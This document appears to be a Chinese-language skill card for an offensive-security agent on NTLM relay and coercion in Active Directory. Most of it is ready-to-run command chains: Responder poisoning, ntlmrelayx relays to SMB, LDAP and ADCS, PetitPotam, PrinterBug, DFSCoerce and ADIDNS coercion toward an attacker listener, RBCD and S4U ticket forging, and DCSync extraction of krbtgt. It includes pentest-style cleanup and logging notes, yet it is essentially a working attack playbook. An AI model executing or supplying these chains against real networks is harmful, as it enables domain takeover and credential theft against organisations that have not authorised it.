---
name: ntlm-relay-coercion
aliases: ["让目标主动来认证我", "中继到ldap直接加权限", "没凭据怎么触发认证", "把机器账号中继进去"]
description: >-
  内网 445/139 开着、SMB 签名不是 required、手上只有一枚普通域账号，要"不爆破拿机器"时用。
  触发：Responder 能收到 NetNTLMv2、`smb2-security-mode` 回 `message signing enabled but not required`、
  出现 MS-RPRN / EFSRPC / DFS 相关面，或已看到 `PetitPotam`/`PrinterBug`/`DFSCoerce` 的报错。
  产出：一条从 netntlm-captured 到 relay-success / 机器账号 / DC 证书的可复现链路。
group: postexp
chain_stage: ③ 边界突破·认证中继
absorbed:
  - ntlm-relay（Responder + ntlmrelayx 四落法）
  - coercion（PetitPotam / PrinterBug / DFSCoerce / ADIDNS 投毒）
  - ADCS ESC8 中继段 / RBCD 与 --escalate-user 落地段
version: 1.0.0
---

# NTLM 中继与强制认证（边界突破）

## 一、触发信号

- 面：内网 `445/139` 开放，且 `nxc smb <CIDR> --gen-relay-list` 能收出一串 `signing:False` 的主机 —— 签名不是 required 才有 SMB 中继。
- 手里只有一枚**普通域账号**（甚至只有域内一台机器上的低权会话），目标是不爆破密码就拿下一台机器或一个 CIFS 会话。
- `Responder` 启动后 poisons 有回显、`/opt/Responder/logs/` 里出现 `NTLMv2-SSP-*.txt` —— 说明 LLMNR/NBT-NS 投毒生效，能收到 NetNTLMv2。
- 强制认证相关面：`MS-RPRN`（Spooler 在跑）、`EFSRPC`（PetitPotam 管道 `lsarpc`/`efsrpc`）、`MS-DFSNM`（`dfscoerce`）、域 DNS 可写（ADIDNS 投毒）。
- 失败文案：`Authenticating against smb://<T>` 后 `STATUS_LOGON_FAILURE` / `SMB signing is required` / `Address already in use`（Responder 占了 445）。

## 二、判据

| 级别 | 判定 | 门槛 |
|---|---|---|
| `netntlm-captured` | 只拿到 `NetNTLMv2` 哈希文件（`NTLMv2-SSP-<IP>.txt`），未中继成功 | 有哈希 + 有受害主机 IP；算线索，不算突破 |
| `relay-success` | ntlmrelayx 回 `Authenticating against <proto>://<T> as <DOM>/<ID> SUCCEED`，且拿到实打实的东西（SAM 段、LDAP 改属性成功、`-socks` 会话可打 445） | 认证成功 + 产物两件齐；只有 `SUCCEED` 一行不够 |
| `machine-account` | 拿到**机器账号维度**的能力：RBCD 写入后 S4U 拿到 `cifs/<T>` 的 administrator 票，或 `--escalate-user` 后 `secretsdump -just-dc-user` 回 krbtgt | 有 S4U/PKINIT 的产物；`add-computer` 自建账号本身不算 |
| `false-positive` | 目标签名 required 导致 SMB 中继不成立、`guest/guest` 类误判、自建机器账号无委派、`-socks` 起来但打不通 | **签名强制记为 false-positive，不是"失败"** —— 这是配置结论，别写进成果 |

硬门槛：`relay-success` 必须能指出**受害主机 → 中继目标**这一对，以及"中继过去以谁的身份做了什么"。写不出这一对的，全部退回 `netntlm-captured`。

## 三、命令

### 3.1 前置三查（判能不能中继、中继到哪）

```bash
nxc smb <CIDR> -u '' -p '' --gen-relay-list relay.txt          # 只收 signing:False，这就是可中继目标清单
nmap -Pn -p445 --script smb2-security-mode <CIDR> | grep -B2 'not required'
nxc ldap <DC> -u '<USER>' -p '<PASS>' -M ldap-checker          # LDAP 签名 / channel binding 是否强制
certipy find -u '<USER>'@<DOMAIN> -p '<PASS>' -dc-ip <DC> -vulnerable -stdout | grep -iE 'ESC8|Web Enrollment'
nxc ldap <DC> -u '<USER>' -p '<PASS>' -M maq                   # MachineAccountQuota ≥1 才能自己造机器账号做 RBCD
```

### 3.2 Responder 起法（必须关掉 SMB/HTTP，否则端口被它占死）

```bash
# 只留 LLMNR/NBT-NS/MDNS 投毒，SMB/HTTP/HTTPS 让给 ntlmrelayx
sudo sed -i 's/^SMB = On/SMB = Off/; s/^HTTP = On/HTTP = Off/; s/^HTTPS = On/HTTPS = Off/' /opt/Responder/Responder.conf
sudo python3 /opt/Responder/Responder.py -I <IFACE> -rdwv
ss -lntp | grep -E ':(80|443|445)\b'          # 必须为空；有输出就是 Responder 还在抢端口
tail -f /opt/Responder/logs/Responder-Session.log
```

### 3.3 ntlmrelayx 四条落法

```bash
# ① SMB：中继到 445 拿 SAM（relay.txt 里的目标签名 not required，且受害身份在该机是本地管理员）
sudo ntlmrelayx.py -tf relay.txt -smb2support -of /tmp/relay-out
sudo ntlmrelayx.py -tf relay.txt -smb2support -socks        # 只要会话：socks 里 use <id>，随后以该身份打 445/5985
# ② LDAP：--escalate-user 把复制权加到自己账号 → 直接 DCSync
sudo ntlmrelayx.py -t ldap://<DC> --escalate-user '<USER>' -smb2support
# ③ LDAPS：RBCD，给受害机器对象写 msDS-AllowedToActOnBehalfOfOtherIdentity
sudo ntlmrelayx.py -t ldaps://<DC> --add-computer 'EVIL$' --delegate-access -smb2support
# ④ HTTP：Exchange EWS / 任意 Web，前提是对端接受 NTLM（响应头里有 `NTLM`）
sudo ntlmrelayx.py -t http://<EXCHANGE>/EWS/Exchange.asmx -smb2support -socks
```

### 3.4 强制认证四法（谁回连，谁就给了我们一枚可中继的身份；`<LISTENER>` 填攻击机 `<VPS>` 的 IP）

```bash
# ① PetitPotam（MS-EFSRPC；未打补丁的机器可不带凭据）
python3 PetitPotam.py -u '<USER>' -p '<PASS>' -d <DOMAIN> <LISTENER> <TARGET>
python3 PetitPotam.py <LISTENER> <TARGET>                                    # 匿名变体
python3 PetitPotam.py -pipe lsarpc -u '<USER>' -p '<PASS>' -d <DOMAIN> <LISTENER> <TARGET>   # efsrpc 被拒换管道
# ② PrinterBug（MS-RPRN，要求目标 Spooler 在跑）
python3 printerbug.py '<DOMAIN>/<USER>:<PASS>'@<TARGET> <LISTENER>
# ③ DFSCoerce（MS-DFSNM）
python3 dfscoerce.py -u '<USER>' -p '<PASS>' -d <DOMAIN> <LISTENER> <TARGET>
# ④ ADIDNS 投毒：先在域 DNS 建一条指向我们的记录，再让目标去解析它（需对该区有写权）
python3 dnstool.py -u '<DOMAIN>\<USER>' -p '<PASS>' -r <RECORD> -a add -t A -d <LISTENER> <DC>
python3 PetitPotam.py -u '<USER>' -p '<PASS>' -d <DOMAIN> <RECORD> <TARGET>
```

### 3.5 `--escalate-user` 与 RBCD 落地

```bash
# --escalate-user 生效判据：本账号能复制 → 直接把 krbtgt 拉下来
sudo ntlmrelayx.py -t ldap://<DC> --escalate-user '<USER>' -smb2support
python3 PetitPotam.py -u '<USER>' -p '<PASS>' -d <DOMAIN> <LISTENER> <DC>
secretsdump.py -just-dc-user krbtgt '<DOMAIN>/<USER>@<DC>' -dc-ip <DC>
# RBCD 落地：机器账号触发 → 写受害机器对象 → S4U2Self/S4U2Proxy
sudo ntlmrelayx.py -t ldaps://<DC> --add-computer 'EVIL$' --delegate-access -smb2support
python3 getST.py -spn cifs/<TARGET> -impersonate administrator -dc-ip <DC> '<DOMAIN>/EVIL$:<PASS>'
KRB5CCNAME=$PWD/administrator.ccache nxc smb <TARGET> -k --no-pass -u administrator
```

### 3.6 中继到 ADCS（ESC8 拿证书）

```bash
curl -s -o /dev/null -w 'web-enroll:%{http_code}\n' http://<CA_HOST>/certsrv/certfnsh.asp   # 401/200 都算面在
sudo ntlmrelayx.py -t http://<CA_HOST>/certsrv/certfnsh.asp -smb2support --adcs --template DomainController
python3 PetitPotam.py -u '<USER>' -p '<PASS>' -d <DOMAIN> <LISTENER> <DC>                    # 让 DC 来认证
base64 -d dc.pfx.b64 > dc.pfx                       # ntlmrelayx 打出的是 base64 证书
certipy auth -pfx dc.pfx -dc-ip <DC>                # PKINIT → NT hash
secretsdump.py -just-dc-user krbtgt '<DOMAIN>/<DC>$@<DC>' -hashes :<NTHASH> -dc-ip <DC>
```

### 3.7 收不到流量时的三查

```bash
nmap -Pn -p445 --script smb2-security-mode <TARGET>                    # ① 签名 required → SMB 落法不成立，改 LDAP/HTTP
nmap -Pn -p445 --script smb-protocols <TARGET>                         # ② 只支持 SMB1 的老目标：ntlmrelayx 必须带 -smb2support，否则握手即断
sudo nc -lvn 445; ss -lntp | grep -E ':(80|445)\b'; sudo iptables -S | grep -E '445|80'   # ③ 端口占用 / 防火墙：受害者到底连不连得进来
```

### 3.8 落库

```bash
printf '| 受害主机 | 中继目标 | 落法 | 判据 | 拿到什么 | 复现命令 |\n|---|---|---|---|---|---|\n' >> runs/<RUN>/03-ntlm-relay.md
printf '| 10.10.10.31 | ldap://10.10.10.10 | --escalate-user | SUCCEED + krbtgt 拉取 | DCSync | ntlmrelayx.py -t ldap://<DC> --escalate-user u1 -smb2support |\n' >> runs/<RUN>/03-ntlm-relay.md
```

## 四、升级路径

| 拿到什么 | 下一步 | 交给谁 |
|---|---|---|
| `netntlm-captured`（只有哈希） | `hashcat -m 5600` 离线破，或转口令喷洒 | `credential-attack` |
| `relay-success` 到 SMB + SAM 段 | PtH 打同口令机器 | `lateral-movement` |
| `--escalate-user` 生效 | DCSync krbtgt → 域管 | `ad-domain-dominance` |
| RBCD 写入成功 | S4U 拿 `cifs/<T>` 的 administrator 票 | `lateral-movement` |
| ESC8 拿到 DC 证书 | PKINIT → NT hash → DCSync | `ad-domain-dominance` |
| 签名全 required、无 NTLM 流量 | 转 IPv6 投毒（mitm6）+ WPAD，或换面 | `ad-domain-dominance` |

## 五、常见假阴性

1. **SMB 签名 required，但 LDAP 没启用签名**：SMB 落法不成立不等于这条线死了 —— 换 `-t ldap://<DC>`/`ldaps://`，中继过去照样能改属性；只把 SMB 那一条记 `false-positive`。
2. **HTTP 中继到 Exchange 需要目标 NTLM 合法**：先看 `WWW-Authenticate` 里有没有 `NTLM`；只回 `Negotiate`（Kerberos only）时中继到底也是 401，别判"exchange 没洞"。
3. **收不到流量其实是 IPv6 未禁用**：LLMNR/NBT-NS 走 IPv4、DNS 优先 IPv6，Responder 在 IPv6 面看不见 —— 受害者上关 IPv6（`netsh interface ipv6 set global randomizeidentifiers=disabled`），或用 mitm6 走 DHCPv6。
4. **中继目标与受害者同机导致回环失败**：同一台机器的 SMB 会话会被复用，ntlmrelayx 直接 `STATUS_LOGON_FAILURE`/access denied；换一台目标，或用 `-socks` 只留会话。
5. **Responder 没关 SMB/HTTP**：ntlmrelayx 起不来报 `Address already in use`，看起来像"没流量"；先 `ss -lntp` 按 §3.2 清端口。
6. **域里禁了 NTLM**（`RestrictNTLM` / `LmCompatibilityLevel=5` 策略）：抓不到任何 NetNTLMv2 是策略结论，不是链路坏了 —— 记 `false-positive` 并在报告写清策略依据。

## 六、清理与留痕

- 先停 ntlmrelayx 再停 Responder（反序会让中继在半握手上挂住）：`pkill -f 'ntlmrelayx.py|Responder.py'`，`ss -lntp | grep -E ':(80|445)\b'` 复核为空。
- 撤 ADIDNS 记录：`python3 dnstool.py -u '<DOMAIN>\<USER>' -p '<PASS>' -r <RECORD> -a delete <DC>`（旧版参数按 `--help` 的实际枚举走），`-a query` 复核已删。
- 还 RBCD 属性：`python3 rbcd.py -delegate-to '<TARGET>$' -action clear -dc-ip <DC> '<DOMAIN>/<USER>:<PASS>'`；删自建机器账号：`rpcclient -U '<DOMAIN>/<USER>%<PASS>' <DC> -c 'deleteuser EVIL$'`。
- 撤 `--escalate-user` 加的 ACE：`dacledit.py -action remove -principal '<USER>' -rights DCSync -target-dn 'DC=<DOMAIN>,DC=local' <DC>`；`certipy auth` 用过的 `*.pfx`/base64 证书删掉。
- 留痕复核（报告里主动写）：DC 的 `4662`（复制权限写入）、`4768/4769`（S4U2Self/2Proxy）、CA 的 `certsrv` 访问日志、`ntlmrelayx` 的 `Authenticating against` 全部贴进 `03-ntlm-relay.md`。

## 七、与相邻卡的分工

- 与 `postexp/lateral-movement`：本卡到"拿到 `relay-success` / 机器账号 / 证书"为止；后面用这份凭据打下一台、PtH、S4U 拿会话那一步归它，本卡不写横向执行。
- 与 `postexp/ad-domain-dominance`：本卡的 `--escalate-user` 与 ESC8 只是**进域管的入口**；Kerberoast/ACL/DCSync/金票的完整收口归它，本卡不写域管闭环。
- 与 `credential-attack`：只捕获不中继（签名全 required、目标不可达）时，NetNTLMv2 的破解与凭据复用交它。
- 与 IPv6 面：本卡只在 §五 提示 IPv6 假阴性，完整 DHCPv6/mitm6 投毒面归 `ad-domain-dominance` 的 IPv6 段。
